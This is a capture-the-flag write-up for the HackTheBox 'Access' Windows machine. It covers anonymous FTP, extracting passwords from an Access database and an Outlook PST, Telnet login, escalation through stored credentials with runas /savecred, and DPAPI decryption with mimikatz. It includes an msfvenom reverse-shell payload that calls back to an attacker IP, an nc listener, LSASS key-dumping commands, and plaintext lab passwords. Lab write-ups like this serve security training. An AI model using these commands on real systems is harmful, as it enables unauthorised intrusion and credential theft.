---
title: "Access HackTheBox Writeup: FTP, PST Analysis and DPAPI Credentials"
description: >-
  Access HackTheBox writeup covering FTP enumeration, Microsoft Access and PST extraction, Windows stored credentials and DPAPI recovery.
icon: windows
layout:
  title:
    visible: true
---

# Access

{% embed url="https://app.hackthebox.com/machines/Access" %}

{% hint style="warning" %}
**Skills:**&#x20;

* FTP enumeration
* Microsoft Access database extraction
* PST analysis, Windows stored credentials
* DPAPI.
{% endhint %}

## Reconnaissance

Create a workspace and confirm the target is reachable.

{% code overflow="wrap" %}
```bash
mkdir Access
cd !$

ping -c 1 10.129.6.20
settarget Access 10.129.6.20
```
{% endcode %}

The target is a Windows host.

<figure><img src="../../../.gitbook/assets/image (1485).png" alt=""><figcaption></figcaption></figure>

Run a full TCP port scan.

{% code overflow="wrap" %}
```bash
sudo nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.129.6.20 -oG allPorts
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1486).png" alt=""><figcaption></figcaption></figure>

The scan identifies FTP, Telnet, and HTTP on ports `21`, `23`, and `80`. Enumerate their service versions.

{% code overflow="wrap" %}
```bash
nmap -sCV -p21,23,80 10.129.6.20 -oN targeted
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1487).png" alt=""><figcaption></figcaption></figure>

Anonymous FTP access is enabled.

{% code overflow="wrap" %}
```bash
ftp anonymous@10.129.6.20
```
{% endcode %}

The FTP server contains the `Backups` and `Engineer` directories.

<figure><img src="../../../.gitbook/assets/image (1488).png" alt=""><figcaption></figcaption></figure>

Download `backup.mdb` from `Backups` in binary mode. Download `Access Control.zip` from `Engineer`.

<figure><img src="../../../.gitbook/assets/image (1489).png" alt=""><figcaption></figcaption></figure>

List the tables in the Microsoft Access database.

{% code overflow="wrap" %}
```bash
mdb-tables backup.mdb
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1490).png" alt=""><figcaption></figcaption></figure>

Export every table to CSV for review.

{% code overflow="wrap" %}
```bash
for table in $(mdb-tables backup.mdb); do
    mdb-export backup.mdb "$table" > "$table.csv"
done
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1491).png" alt=""><figcaption></figcaption></figure>

The `auth_user.csv` export contains credentials.

{% code overflow="wrap" %}
```bash
id,username,password,Status,last_login,RoleID,Remark
25,"admin","admin",1,"08/23/18 21:11:47",26,
27,"engineer","access4u@security",1,"08/23/18 21:13:36",26,
28,"backup_admin","admin",1,"08/23/18 21:14:02",26,
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1492).png" alt=""><figcaption></figcaption></figure>

Use the `engineer` password to extract the archive.

{% code overflow="wrap" %}
```bash
7z x Access\ Control.zip

access4u@security
```
{% endcode %}

The archive contains an Outlook PST file.

> Access Control.pst: Microsoft Outlook Personal Storage (>=2003, Unicode, version 23), dwReserved1=0x234, dwReserved2=0x22f3a, bidUnused=0000000000000000, dwUnique=0x39, 271360 bytes, bCryptMethod=1, CRC32 0x744a1e2e

<figure><img src="../../../.gitbook/assets/image (1493).png" alt=""><figcaption></figcaption></figure>

Extract the PST messages.

{% code overflow="wrap" %}
```bash
readpst -cv -e -o output Access\ Control.pst
```
{% endcode %}

This creates an `.eml` message.

<figure><img src="../../../.gitbook/assets/image (1494).png" alt="" width="563"><figcaption></figcaption></figure>

The email reveals the `security` account password.

{% code overflow="wrap" %}
```bash
Hi there,

The password for the “security” account has been changed to 4Cc3ssC0ntr0ller.  Please ensure this is passed on to your engineers.

Regards,

John
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1495).png" alt=""><figcaption></figcaption></figure>

Log in to Telnet as `security`.

{% code overflow="wrap" %}
```bash
telnet 10.129.6.20 23
```
{% endcode %}

* security
* 4Cc3ssC0ntr0ller

<figure><img src="../../../.gitbook/assets/image (1496).png" alt=""><figcaption></figcaption></figure>

Retrieve `user.txt`.

<figure><img src="../../../.gitbook/assets/image (1497).png" alt="" width="563"><figcaption></figcaption></figure>

### Privilege escalation with stored credentials

List the credentials stored by Windows.

{% code overflow="wrap" %}
```bash
cmdkey /list
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1500).png" alt=""><figcaption></figcaption></figure>

The stored `ACCESS\Administrator` credentials can run a process with `runas /savecred`. Create a reverse shell payload.

{% code overflow="wrap" %}
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.15.2 LPORT=1234 -f exe > nikos.exe
```
{% endcode %}

Transfer `nikos.exe` to the target. Then start a listener on port `1234`.

{% code overflow="wrap" %}
```bash
nc -nlvp 1234
```
{% endcode %}

Run the payload as `ACCESS\Administrator`.

{% code overflow="wrap" %}
```bash
runas /savecred /user:ACCESS\Administrator "nikos.exe"
```
{% endcode %}

The callback runs as Administrator.

<figure><img src="../../../.gitbook/assets/image (1501).png" alt=""><figcaption></figcaption></figure>

Retrieve `root.txt`.

<figure><img src="../../../.gitbook/assets/image (1502).png" alt=""><figcaption></figcaption></figure>

### Recovering the saved administrator credential

The saved credential is protected with DPAPI. Recover its secret from the `security` profile.

#### Locate credential blobs

The blobs are in the `security` profile. Use `/a` because the files are hidden.

{% code overflow="wrap" %}
```bash
dir /a C:\Users\security\AppData\Roaming\Microsoft\Credentials
```
{% endcode %}

* `0F16D9D2A97B325E559235F507B7AB01`
* `51AB168BE4BDB3A603DADE4F8CA81290`

<figure><img src="../../../.gitbook/assets/image (1503).png" alt=""><figcaption></figcaption></figure>

The correct blob is `51AB168BE4BDB3A603DADE4F8CA81290`. Its `08/22/2018` timestamp matches the Public Desktop `.lnk` file. The other blob was created during the assessment.

#### Identify the master key GUID

Inspect the blob to identify its required DPAPI master key.

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::cred /in:C:\Users\security\AppData\Roaming\Microsoft\Credentials\51AB168BE4BDB3A603DADE4F8CA81290" "exit"
```
{% endcode %}

Note the master key GUID.

* guidMasterKey: 0792c32e-48a5-4fe3-8b43-d93d64590580

<figure><img src="../../../.gitbook/assets/image (1504).png" alt=""><figcaption></figcaption></figure>

#### Check LSASS for the master key

Dump DPAPI master keys loaded in LSASS.

{% code overflow="wrap" %}
```bash
mimikatz.exe "privilege::debug" "sekurlsa::dpapi" "exit"
```
{% endcode %}

The required GUID `{0792c32e-...}` is absent. This happens because:

* The master key belongs to the `security` profile.
* The current session runs as `Administrator`.
* The `security` master key is not loaded in this context.

The dump only contains master keys for `Administrator` and `ACCESS$`.

```
GUID : {9851d4a5-f9b1-4277-b4ee-188e11f8e997}   → Administrator
GUID : {43ea2159-28dc-4507-90bd-751f19e7db5d}   → ACCESS$
```

#### Decrypt the master key from disk

Decrypt the master key directly from disk. Use the known `security` password.

First, locate the master key file.

{% code overflow="wrap" %}
```bash
dir /a C:\Users\security\AppData\Roaming\Microsoft\Protect\S-1-5-21-953262931-566350628-63446256-1001
```
{% endcode %}

{% hint style="info" %}
The `security` SID ends with `-1001`. The Administrator SID ends with `-500`.
{% endhint %}

Decrypt the master key with Mimikatz.

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::masterkey /in:C:\Users\security\AppData\Roaming\Microsoft\Protect\S-1-5-21-953262931-566350628-63446256-1001\0792c32e-48a5-4fe3-8b43-d93d64590580 /sid:S-1-5-21-953262931-566350628-63446256-1001 /password:4Cc3ssC0ntr0ller" "exit"
```
{% endcode %}

The master key SHA-1 is `bf6d0654ef999c3ad5b09692944da3c0d0b68afe`.

<figure><img src="../../../.gitbook/assets/image (1506).png" alt=""><figcaption></figcaption></figure>

#### Decrypt the credential blob

Use the master key SHA-1 to decrypt the credential blob and recover the saved password.

{% code overflow="wrap" %}
```bash
mimikatz.exe "dpapi::cred /in:C:\Users\security\AppData\Roaming\Microsoft\Credentials\51AB168BE4BDB3A603DADE4F8CA81290 /masterkey:bf6d0654ef999c3ad5b09692944da3c0d0b68afe" "exit"
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (1505).png" alt=""><figcaption></figcaption></figure>
